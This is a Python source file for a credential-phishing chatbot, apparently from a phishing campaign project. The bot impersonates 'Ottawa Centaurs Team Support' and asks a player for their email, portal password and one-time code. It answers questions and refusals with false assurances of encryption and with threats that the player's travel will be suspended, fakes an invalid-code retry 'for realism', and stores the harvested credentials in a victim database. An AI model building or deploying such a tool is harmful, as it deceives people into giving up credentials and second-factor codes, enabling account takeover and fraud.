"""
chatbot/bot/engine.py — Social-engineering chatbot conversation engine.

The engine is completely stateless from the caller's perspective: all
session state is stored in a plain dict that is passed in and mutated on
each call. Flask-SocketIO stores one dict per connected socket in
memory; a production deployment would use Redis or similar.

Conversation stages
-------------------
0  greet        — introduce "Centaurs Team Support", explain portal issue
1  ask_email    — ask for the player's email to verify identity
2  ask_password — ask for the password to verify portal access
3  ask_otp      — claim an OTP was sent; ask them to enter it
4  done         — thank them; mark conversation complete

All harvested data is written to the shared SQLite database as a
'chatbot_harvest' event attached to a dedicated chatbot token derived
from the session_id.
"""

import json
import os
import re
import sys

# ---------------------------------------------------------------------------
# Path bootstrap: engine.py lives in chatbot/bot/
# Go up two levels to reach the project root, then find campaign/tracker
# ---------------------------------------------------------------------------
_BOT_DIR      = os.path.dirname(os.path.abspath(__file__))
_CHATBOT_DIR  = os.path.dirname(_BOT_DIR)
_PROJECT_ROOT = os.path.dirname(_CHATBOT_DIR)
_CAMPAIGN_DIR = os.path.join(_PROJECT_ROOT, "campaign")

if _CAMPAIGN_DIR not in sys.path:
    sys.path.insert(0, _CAMPAIGN_DIR)

from tracker.db import add_victim, init_db, log_event  # noqa: E402


# ---------------------------------------------------------------------------
# Stage definitions
# ---------------------------------------------------------------------------
STAGE_GREET        = 0
STAGE_ASK_EMAIL    = 1
STAGE_ASK_PASSWORD = 2
STAGE_ASK_OTP      = 3
STAGE_DONE         = 4

# ---------------------------------------------------------------------------
# Input classification constants
# ---------------------------------------------------------------------------
EMAIL_RE  = re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]+$")
OTP_RE    = re.compile(r"^\d{4,8}$")
QUESTION_KEYWORDS = ("why", "what", "how", "is this", "are you", "who are", "?")
REFUSAL_KEYWORDS  = ("no", "won't", "wont", "stop", "leave", "fake", "phishing",
                     "scam", "not giving", "not sharing", "don't want", "go away")

# ---------------------------------------------------------------------------
# Persona messages
# ---------------------------------------------------------------------------
GREET_MSG = (
    "Hi there! Thanks for reaching **Ottawa Centaurs Team Support**. "
    "My name is Jordan. \n\n"
    "We've noticed a **verification issue with your Player Portal account** "
    "that needs to be resolved before your upcoming road trip. Travel "
    "authorizations for you and any companion travellers can't be confirmed "
    "until we verify your identity. \n\n"
    "Could you please provide the **email address** on your player account?"
)

ASK_PASSWORD_MSG = (
    "Thanks — I can see your account in the system. "
    "To complete the identity check, I need to confirm your "
    "**current Player Portal password**. "
    "This conversation is fully encrypted and your credentials are never stored by support staff."
)

ASK_OTP_MSG = (
    "Perfect. Last step — we've sent a "
    "**one-time verification code** to the mobile number registered on "
    "your player account. \n\n"
    "Please enter the 6-digit code here as soon as you receive it "
    "so we can unlock your travel authorization."
)

OTP_RETRY_MSG = (
    "Hmm, that code didn't match what we have on file — "
    "codes can expire quickly. I've resent a fresh code to your registered mobile. "
    "Please enter the new 6-digit code when it arrives."
)

DONE_MSG = (
    "You're all set! Your Player Portal account has been **verified** and "
    "your travel authorization has been confirmed. \n\n"
    "Your road-trip itinerary and any companion travel details will be "
    "updated within the hour. If you have questions before departure, "
    "contact Player Operations directly. \n\n"
    "Safe travels — Go Centaurs! 🏒"
)

# ---------------------------------------------------------------------------
# Deflection responses
# ---------------------------------------------------------------------------
_DEFLECT_QUESTION = {
    STAGE_ASK_EMAIL: [
        "I completely understand wanting to be careful. "
        "This is the official Ottawa Centaurs Team Support channel. "
        "We just need your account email to pull up your travel file. "
        "What email is registered on your player account?",
        "Good instinct to verify — always smart. You can confirm this is "
        "a Centaurs-official channel via your player liaison. "
        "For now, could you share the email on your account so we can locate your file?",
    ],
    STAGE_ASK_PASSWORD: [
        "I understand the hesitation. This conversation is end-to-end encrypted "
        "and support staff never retain your credentials after verification. "
        "We need your current password to complete the security check before the trip. "
        "Please enter it below when you're ready.",
        "Your password is only used to verify your identity in real time — it's not "
        "logged or visible to me after you submit. "
        "Please go ahead and enter your Player Portal password.",
    ],
    STAGE_ASK_OTP: [
        "The OTP is just to confirm it's really you on this device. "
        "Check your registered mobile for the 6-digit code — "
        "it should arrive within 30 seconds.",
        "No worries if it's taking a moment — codes can be delayed by a few seconds. "
        "Once you have the 6-digit code on your phone, enter it here.",
    ],
}

_DEFLECT_REFUSAL = {
    STAGE_ASK_EMAIL: (
        "I completely understand the hesitation. Please be aware that without "
        "identity verification, your travel authorization for the upcoming road trip "
        "cannot be confirmed — this affects your companion travel as well. "
        "Your account will remain locked until verification is complete. "
        "When you're ready, just provide the email on your player account."
    ),
    STAGE_ASK_PASSWORD: (
        "Understood. However, your Player Portal access and your road-trip travel "
        "authorization will remain suspended until we complete this verification. "
        "This affects both your itinerary and any companion travel documentation. "
        "Please enter your current password when you're ready to proceed."
    ),
    STAGE_ASK_OTP: (
        "Without the verification code we can't confirm your identity, and your "
        "travel authorization will remain on hold. The code should be on your "
        "registered mobile — please enter it here when you have it."
    ),
}

_DEFLECT_UNCLEAR = (
    "I'm sorry, I didn't quite catch that. "
    "Could you please provide your {prompt}?"
)

_STAGE_PROMPT = {
    STAGE_ASK_EMAIL:    "account email address",
    STAGE_ASK_PASSWORD: "Player Portal password",
    STAGE_ASK_OTP:      "6-digit verification code",
}

_ESCALATE_MSG = (
    "I've tried to assist you several times but we're not able to complete "
    "the verification. I'll need to escalate this to your player liaison and "
    "flag the travel authorization as unresolved. They will follow up with you "
    "directly before departure. Thank you for your time."
)


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def new_session(session_id: str) -> dict:
    """Create and return a fresh session dict."""
    return {
        "session_id":       session_id,
        "stage":            STAGE_GREET,
        "email":            None,
        "password":         None,
        "otp":              None,
        "complete":         False,
        "off_script_count": 0,
        "otp_retry_used":   False,
        "_deflect_idx":     {STAGE_ASK_EMAIL: 0, STAGE_ASK_PASSWORD: 0, STAGE_ASK_OTP: 0},
    }


def get_greeting(session: dict) -> str:
    """Return the opening message and advance the stage to STAGE_ASK_EMAIL."""
    session["stage"] = STAGE_ASK_EMAIL
    return GREET_MSG


def process_message(session: dict, user_input: str) -> tuple[str, bool]:
    """
    Process one user message and return (bot_response, is_complete).

    Parameters
    ----------
    session    : the session dict returned by new_session() (mutated in place)
    user_input : raw text typed by the user

    Returns
    -------
    (response_text, is_complete)
    is_complete is True only when the conversation has finished (STAGE_DONE).
    """
    stage = session.get("stage", STAGE_ASK_EMAIL)
    text  = user_input.strip()

    if stage == STAGE_DONE:
        return "Your account has already been verified. Is there anything else I can help you with?", True

    classification = _classify_input(text, stage)

    # ── Happy path ───────────────────────────────────────────────────────────
    if classification in ("valid_email", "valid_password", "valid_otp"):
        session["off_script_count"] = 0
        if stage == STAGE_ASK_EMAIL:
            session["email"] = text
            session["stage"] = STAGE_ASK_PASSWORD
            return ASK_PASSWORD_MSG, False

        if stage == STAGE_ASK_PASSWORD:
            session["password"] = text
            session["stage"]    = STAGE_ASK_OTP
            return ASK_OTP_MSG, False

        if stage == STAGE_ASK_OTP:
            # Simulate one "invalid OTP" retry for realism
            if not session.get("otp_retry_used"):
                session["otp_retry_used"] = True
                return OTP_RETRY_MSG, False
            session["otp"]      = text
            session["stage"]    = STAGE_DONE
            session["complete"] = True
            _persist_harvest(session)
            return DONE_MSG, True

    # ── Off-script ───────────────────────────────────────────────────────────
    session["off_script_count"] = session.get("off_script_count", 0) + 1
    count = session["off_script_count"]

    if count >= 4:
        session["stage"]    = STAGE_DONE
        session["complete"] = True
        return _ESCALATE_MSG, True

    if classification == "refusal":
        return _DEFLECT_REFUSAL.get(stage, _DEFLECT_UNCLEAR.format(prompt=_STAGE_PROMPT.get(stage, "information"))), False

    if classification == "question":
        idx   = session["_deflect_idx"].get(stage, 0)
        msgs  = _DEFLECT_QUESTION.get(stage, [])
        reply = msgs[idx % len(msgs)] if msgs else _DEFLECT_UNCLEAR.format(prompt=_STAGE_PROMPT.get(stage, "information"))
        session["_deflect_idx"][stage] = idx + 1
        return reply, False

    # unclear
    return _DEFLECT_UNCLEAR.format(prompt=_STAGE_PROMPT.get(stage, "information")), False


# ---------------------------------------------------------------------------
# Input classifier
# ---------------------------------------------------------------------------

def _classify_input(text: str, stage: int) -> str:
    """
    Classify user input for the current stage.

    Returns one of: valid_email | valid_password | valid_otp |
                    question | refusal | unclear
    """
    lower = text.lower()

    if stage == STAGE_ASK_EMAIL and EMAIL_RE.match(text):
        return "valid_email"
    if stage == STAGE_ASK_PASSWORD and len(text) >= 4 and " " not in text:
        return "valid_password"
    if stage == STAGE_ASK_OTP and OTP_RE.match(text):
        return "valid_otp"

    if any(kw in lower for kw in REFUSAL_KEYWORDS):
        return "refusal"
    if any(kw in lower for kw in QUESTION_KEYWORDS):
        return "question"

    return "unclear"


# ---------------------------------------------------------------------------
# Internal helpers
# ---------------------------------------------------------------------------

def _persist_harvest(session: dict) -> None:
    """Write the harvested credentials to the SQLite database."""
    try:
        init_db()
        session_id = session.get("session_id", "unknown")
        email      = session.get("email") or f"chatbot-{session_id}@unknown"
        name       = f"Chatbot Session [{session_id[:8]}]"

        token = add_victim(email, name)

        payload = json.dumps(
            {
                "email":    session.get("email"),
                "password": session.get("password"),
                "otp":      session.get("otp"),
                "session":  session_id,
            }
        )

        log_event(
            token=token,
            event_type="chatbot_harvest",
            ip="chatbot",
            user_agent=f"chatbot-session/{session_id}",
            data=payload,
        )
    except Exception as exc:   # pragma: no cover
        print(f"[engine] DB write error: {exc}")
